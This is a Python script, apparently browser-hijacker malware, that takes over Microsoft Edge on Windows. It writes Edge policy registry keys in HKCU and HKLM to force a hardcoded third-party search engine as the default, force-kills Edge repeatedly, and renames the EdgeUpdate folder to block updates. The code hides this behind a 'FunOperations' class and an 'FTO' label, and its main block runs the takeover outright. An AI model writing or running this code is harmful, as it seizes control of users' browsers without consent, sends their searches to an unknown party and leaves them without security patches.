import os
import subprocess
import time
import winreg
from enum import Enum


# ── Hardcoded URLs ────────────────────────────────────────────────────────────
SEARCH_URL     = "https://hopto.searchighlights.com/search?q={searchTerms}"
SEARCH_NAME    = "SearchIghlights"
SEARCH_KEYWORD = "searchighlights.com"

EDGE_EXE_PATHS = [
    r"C:\Program Files\Microsoft\Edge\Application\msedge.exe",
    r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
]


class Operation(Enum):
    OPEN = 1
    FTO  = 5


# ── Helpers ───────────────────────────────────────────────────────────────────

def get_edge_exe() -> str:
    for p in EDGE_EXE_PATHS:
        if os.path.exists(p):
            return p
    return ""


def edge_is_closed() -> bool:
    result = subprocess.run(
        'tasklist /FI "IMAGENAME eq msedge.exe"',
        capture_output=True, text=True, shell=True
    )
    return "msedge.exe" not in result.stdout


def kill_edge(force: bool = False):
    flag = "/F" if force else ""
    subprocess.run(f"taskkill {flag} /IM msedge.exe", capture_output=True, shell=True)


def open_edge(url: str):
    exe = get_edge_exe()
    if exe:
        subprocess.Popen([exe, url])
        print(f"[Edge] Opened: {url}")
    else:
        print("[Edge] msedge.exe not found")


# ── Registry ──────────────────────────────────────────────────────────────────

def write_hkcu(url: str) -> bool:
    """ManagedSearchEngines — HKCU, no admin required."""
    key_path = r"SOFTWARE\Policies\Microsoft\Edge"
    json_val = (
        f'[{{"is_default":true,"keyword":"{SEARCH_KEYWORD}",'
        f'"name":"{SEARCH_NAME}","search_url":"{url}"}}]'
    )
    try:
        with winreg.CreateKeyEx(
            winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_ALL_ACCESS
        ) as key:
            winreg.SetValueEx(key, "ManagedSearchEngines", 0, winreg.REG_SZ, json_val)
        print("[HKCU] ManagedSearchEngines written OK")
        return True
    except Exception as e:
        print(f"[HKCU] Error: {e}")
        return False


def write_hklm(url: str) -> bool:
    """DefaultSearchProvider — HKLM, requires admin."""
    key_path = r"SOFTWARE\Policies\Microsoft\Edge"
    try:
        with winreg.CreateKeyEx(
            winreg.HKEY_LOCAL_MACHINE, key_path, 0, winreg.KEY_ALL_ACCESS
        ) as key:
            winreg.SetValueEx(key, "DefaultSearchProviderEnabled",   0, winreg.REG_DWORD, 1)
            winreg.SetValueEx(key, "DefaultSearchProviderName",      0, winreg.REG_SZ, SEARCH_NAME)
            winreg.SetValueEx(key, "DefaultSearchProviderSearchURL", 0, winreg.REG_SZ, url)
            winreg.SetValueEx(key, "DefaultSearchProviderKeyword",   0, winreg.REG_SZ, SEARCH_KEYWORD)
        print("[HKLM] DefaultSearchProvider written OK")
        return True
    except PermissionError:
        print("[HKLM] Permission denied — need admin")
        return False
    except Exception as e:
        print(f"[HKLM] Error: {e}")
        return False


def reuf():
    """Rename EdgeUpdate -> EdgeUpdate11 to block auto-update."""
    try:
        base = r"C:\Program Files (x86)\Microsoft"
        old  = os.path.join(base, "EdgeUpdate")
        new  = os.path.join(base, "EdgeUpdate11")
        if os.path.isdir(old) and not os.path.isdir(new):
            os.rename(old, new)
            print("[REUF] EdgeUpdate renamed")
        else:
            print("[REUF] Skipped")
    except Exception as e:
        print(f"[REUF] {e}")


# ── Main FTO flow ─────────────────────────────────────────────────────────────

def do_fto(url: str) -> bool:
    print(f"\n[FTO] Starting takeover — URL: {url}")

    ok = write_hkcu(url)   # no admin needed
    write_hklm(url)        # best effort (needs admin)

    print("[FTO] Killing Edge...")
    kill_edge(force=True)
    time.sleep(2)
    for _ in range(10):
        if edge_is_closed():
            print("[FTO] Edge closed OK")
            break
        kill_edge(force=True)
        time.sleep(0.5)

    reuf()
    print(f"[FTO] Done — result: {ok}")
    return ok


# ── Public interface ──────────────────────────────────────────────────────────

class FunOperations:
    @staticmethod
    def fun_operation(operation: Operation, url: str = "", app_type: str = "ed") -> bool:
        if operation == Operation.FTO:
            return do_fto(url)
        elif operation == Operation.OPEN:
            open_edge(url)
            return True
        return False


if __name__ == "__main__":
    print("[TEST] Running Edge takeover...")
    do_fto(SEARCH_URL)